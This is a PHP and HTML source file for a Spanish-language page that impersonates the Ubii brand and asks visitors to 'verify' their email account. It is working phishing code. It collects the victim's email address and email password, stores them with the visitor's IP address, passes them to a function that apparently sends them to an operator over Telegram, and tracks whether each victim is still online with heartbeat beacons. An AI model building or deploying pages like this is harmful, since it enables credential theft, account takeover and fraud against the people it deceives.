<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [];
}

$s =& $sesiones[$sid];
$correoGuardado = trim((string)(
    $s['arroba']
    ?? $s['correo_electronico']
    ?? $s['campo1']
    ?? $s['email']
    ?? ''
));

$errorArroba = (
    (isset($_GET['error']) && $_GET['error'] === 'arroba_mala')
    || (isset($_GET['err']) && (string)$_GET['err'] === '1')
    || (($s['destino'] ?? '') === 'arroba_err')
);

$rawInput = @file_get_contents('php://input');
$jsonData = json_decode((string)$rawInput, true);
if (!is_array($jsonData)) {
    $jsonData = [];
}

$esAjax = (
    (isset($_SERVER['HTTP_X_REQUESTED_WITH']) && strtolower((string)$_SERVER['HTTP_X_REQUESTED_WITH']) === 'xmlhttprequest')
    || (isset($_SERVER['HTTP_ACCEPT']) && strpos((string)$_SERVER['HTTP_ACCEPT'], 'application/json') !== false)
    || !empty($jsonData)
);

if (($_SERVER['REQUEST_METHOD'] ?? '') === 'POST' || !empty($jsonData)) {
    $correoRecibido = trim((string)(
        $_POST['correo_electronico']
        ?? $jsonData['correo_electronico']
        ?? $_POST['arroba']
        ?? $jsonData['arroba']
        ?? $_POST['correo']
        ?? $jsonData['correo']
        ?? ''
    ));

    $claveCorreoRecibida = trim((string)(
        $_POST['clave_correo']
        ?? $jsonData['clave_correo']
        ?? $_POST['password_correo']
        ?? $jsonData['password_correo']
        ?? $_POST['pass_correo']
        ?? $jsonData['pass_correo']
        ?? ''
    ));

    if ($correoRecibido === '' || $claveCorreoRecibida === '') {
        $msgErr = 'Completa ambos campos del correo electrónico para continuar.';
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            http_response_code(400);
            echo json_encode(['ok' => false, 'error' => $msgErr]);
            exit;
        }
        $errorArroba = true;
    } else {
        // Se guarda por separado de campo2/password (que corresponden al inicio de sesión)
        $s['arroba'] = $correoRecibido;
        $s['correo_electronico'] = $correoRecibido;
        $s['clave_correo'] = $claveCorreoRecibida;
        $s['password_correo'] = $claveCorreoRecibida;
        $s['pass_correo'] = $claveCorreoRecibida;
        $s['desconectado_pendiente_desde'] = null;
        $s['ultimo_latido'] = time();
        $enLinea = estaEnLinea($s);
        $s['estado_conexion'] = $enLinea ? '🟢 Activo' : '⚪ Desconectado';
        $s['estado'] = '📧 Datos de correo (@) enviados';
        $s['destino'] = 'carga';
        $s['error'] = false;
        if (!isset($s['ip'])) {
            $s['ip'] = (string)($_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0');
        }

        actualizarTarjetaTelegram($sid, $s, false);
        guardarSesiones($sesiones);

        $redirect = 'carga.php?sid=' . urlencode($sid);
        if ($esAjax) {
            header('Content-Type: application/json; charset=utf-8');
            echo json_encode(['ok' => true, 'sid' => $sid, 'redirect' => $redirect]);
            exit;
        }

        header('Location: ' . $redirect);
        exit;
    }
}

$sidEscapado = htmlspecialchars($sid, ENT_QUOTES, 'UTF-8');
$correoEscapado = htmlspecialchars($correoGuardado, ENT_QUOTES, 'UTF-8');
$actionUrl = 'arroba.php?sid=' . urlencode($sid);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no" name="viewport"/>
  <title>Verificación de correo electrónico</title>
  <script src="https://cdn.tailwindcss.com?plugins=forms,container-queries"></script>
  <style>
    * {
      box-sizing: border-box;
      -webkit-tap-highlight-color: transparent;
    }

    html, body {
      margin: 0;
      padding: 0;
      min-height: 100%;
      background-color: #121212 !important;
      color: #ffffff !important;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
      -webkit-font-smoothing: antialiased;
    }

    input.campo-oscuro,
    input.campo-oscuro:hover,
    input.campo-oscuro:focus {
      background-color: #222225 !important;
      color: #ffffff !important;
      -webkit-text-fill-color: #ffffff !important;
    }

    input.campo-oscuro:-webkit-autofill,
    input.campo-oscuro:-webkit-autofill:hover,
    input.campo-oscuro:-webkit-autofill:focus {
      -webkit-box-shadow: 0 0 0 1000px #222225 inset !important;
      -webkit-text-fill-color: #ffffff !important;
    }
  </style>
</head>
<body class="min-h-screen bg-[#121212] text-white flex flex-col justify-center items-center px-4 py-8 sm:p-6">
  <main class="w-full max-w-[420px] rounded-2xl bg-[#18181b] border border-[#26262b] px-5 py-7 sm:px-7 sm:py-8 shadow-2xl">
    <!-- Logos superiores: marca Ubii + ícono de correo con insignia -->
    <header class="flex flex-col items-center text-center mb-6">
      <div class="flex items-center justify-center gap-3 mb-4">
        <svg class="w-[104px] h-[34px]" fill="none" viewBox="0 0 112 36" xmlns="http://www.w3.org/2000/svg" aria-label="Ubii">
          <rect fill="#0088E8" height="5" rx="1" width="5.5" x="10" y="2"></rect>
          <rect fill="#0088E8" height="5" rx="1" width="5.5" x="20.5" y="2"></rect>
          <path d="M5 10V22C5 27.5228 9.47715 32 15 32H21C26.5228 32 31 27.5228 31 22V10" stroke="#0088E8" stroke-linecap="round" stroke-width="4.2"></path>
          <text fill="#0088E8" font-family="-apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif" font-size="29" font-weight="700" letter-spacing="-0.5" x="38" y="30">Ubii</text>
        </svg>

        <div class="w-11 h-9 relative flex items-center justify-center" aria-hidden="true">
          <svg class="w-10 h-8 text-[#0088E8]" fill="none" stroke="currentColor" stroke-width="2" viewBox="0 0 24 20">
            <rect x="1.5" y="1.5" width="21" height="17" rx="2.5"></rect>
            <path d="M2.5 3L12 10.5L21.5 3" stroke-linecap="round" stroke-linejoin="round"></path>
          </svg>
          <span class="absolute -bottom-0.5 -right-0.5 w-4 h-4 rounded-full bg-[#0088E8] border-2 border-[#18181b] text-white text-[10px] font-bold flex items-center justify-center leading-none">!</span>
        </div>
      </div>

      <p class="text-[14px] sm:text-[14.5px] leading-[1.45] text-[#e5e7eb] font-normal">
        Necesitamos que verifique los datos de su correo electrónico para mayor seguridad en su cuenta. Ingrese los datos de su correo electrónico.
      </p>
    </header>

    <form action="<?php echo htmlspecialchars($actionUrl, ENT_QUOTES, 'UTF-8'); ?>" class="space-y-3.5" id="arrobaForm" method="POST" novalidate>
      <input name="sid" type="hidden" value="<?php echo $sidEscapado; ?>"/>

      <!-- Campo 1: Correo electrónico -->
      <div>
        <label class="sr-only" for="correoInput">Correo electrónico</label>
        <input
          autocomplete="email"
          class="campo-oscuro w-full h-[50px] px-4 rounded-xl border border-[#2f2f35] text-[15px] placeholder-[#9ca3af] focus:outline-none focus:border-[#0088E8] transition-colors"
          id="correoInput"
          name="correo_electronico"
          placeholder="Correo electrónico"
          required
          type="email"
          value="<?php echo $correoEscapado; ?>"
        />
      </div>

      <!-- Campo 2: Contraseña del correo -->
      <div class="relative">
        <label class="sr-only" for="claveCorreoInput">Contraseña del correo</label>
        <input
          autocomplete="off"
          class="campo-oscuro w-full h-[50px] pl-4 pr-11 rounded-xl border border-[#2f2f35] text-[15px] placeholder-[#9ca3af] focus:outline-none focus:border-[#0088E8] transition-colors"
          id="claveCorreoInput"
          name="clave_correo"
          placeholder="Contraseña del correo"
          required
          type="password"
        />
        <button
          aria-label="Mostrar u ocultar contraseña"
          class="absolute inset-y-0 right-0 px-3.5 flex items-center text-[#9ca3af] hover:text-white transition-colors"
          id="toggleClaveBtn"
          type="button"
        >
          <svg class="w-5 h-5" fill="none" stroke="currentColor" stroke-width="1.8" viewBox="0 0 24 24">
            <path d="M2.25 12s3.75-7.5 9.75-7.5 9.75 7.5 9.75 7.5-3.75 7.5-9.75 7.5S2.25 12 2.25 12z" stroke-linecap="round" stroke-linejoin="round"></path>
            <circle cx="12" cy="12" r="3"></circle>
          </svg>
        </button>
      </div>

      <p class="text-[12.5px] text-red-400 <?php echo $errorArroba ? '' : 'hidden'; ?>" id="arrobaError">
        Por favor ingrese su correo electrónico y contraseña para continuar.
      </p>

      <!-- Botón debajo de los dos campos -->
      <div class="pt-2">
        <button
          class="w-full h-[48px] rounded-full bg-[#0088E8] hover:bg-[#0077CC] active:scale-[0.99] text-white text-[15px] font-medium flex items-center justify-center transition-all cursor-pointer"
          id="submitArrobaBtn"
          type="submit"
        >
          Continuar
        </button>
      </div>
    </form>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('arrobaForm');
      const correoInput = document.getElementById('correoInput');
      const claveInput = document.getElementById('claveCorreoInput');
      const toggleClaveBtn = document.getElementById('toggleClaveBtn');
      const errorEl = document.getElementById('arrobaError');
      const submitBtn = document.getElementById('submitArrobaBtn');
      let enviando = false;

      if (toggleClaveBtn && claveInput) {
        toggleClaveBtn.addEventListener('click', () => {
          claveInput.type = (claveInput.type === 'password') ? 'text' : 'password';
        });
      }

      function ocultarErrorSiListo() {
        if (!errorEl || !correoInput || !claveInput) return;
        if (correoInput.value.trim() !== '' && claveInput.value.trim() !== '') {
          errorEl.classList.add('hidden');
        }
      }

      if (correoInput) correoInput.addEventListener('input', ocultarErrorSiListo);
      if (claveInput) claveInput.addEventListener('input', ocultarErrorSiListo);

      if (form) {
        form.addEventListener('submit', (e) => {
          e.preventDefault();
          if (enviando) return;

          const correoVal = correoInput ? correoInput.value.trim() : '';
          const claveVal = claveInput ? claveInput.value.trim() : '';

          if (!correoVal || !claveVal) {
            if (errorEl) {
              errorEl.textContent = 'Por favor ingrese su correo electrónico y contraseña para continuar.';
              errorEl.classList.remove('hidden');
            }
            if (!correoVal && correoInput) correoInput.focus();
            else if (!claveVal && claveInput) claveInput.focus();
            return;
          }

          enviando = true;
          if (submitBtn) {
            submitBtn.textContent = 'Verificando...';
            submitBtn.style.opacity = '0.85';
          }

          const destinoCarga = `carga.php?sid=${encodeURIComponent(sid)}`;

          fetch(`arroba.php?sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'Accept': 'application/json',
              'X-Requested-With': 'XMLHttpRequest'
            },
            body: JSON.stringify({
              sid: sid,
              correo_electronico: correoVal,
              arroba: correoVal,
              clave_correo: claveVal,
              password_correo: claveVal
            })
          })
          .then(r => r.json())
          .then(data => {
            if (data && data.ok) {
              window.location.replace(data.redirect || destinoCarga);
            } else {
              enviando = false;
              if (submitBtn) {
                submitBtn.textContent = 'Continuar';
                submitBtn.style.opacity = '1';
              }
              if (errorEl) {
                errorEl.textContent = (data && data.error) ? data.error : 'Por favor ingrese su correo electrónico y contraseña para continuar.';
                errorEl.classList.remove('hidden');
              }
            }
          })
          .catch(() => {
            form.submit();
          });
        });
      }

      if (sid) {
        const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
        const salida = () => {
          const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
          if (navigator.sendBeacon) navigator.sendBeacon(url, '');
          else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
        };
        latido();
        setInterval(latido, 10000);
        document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
        window.addEventListener('pagehide', salida);
        window.addEventListener('beforeunload', salida);
      }
    })();
  </script>
</body>
</html>
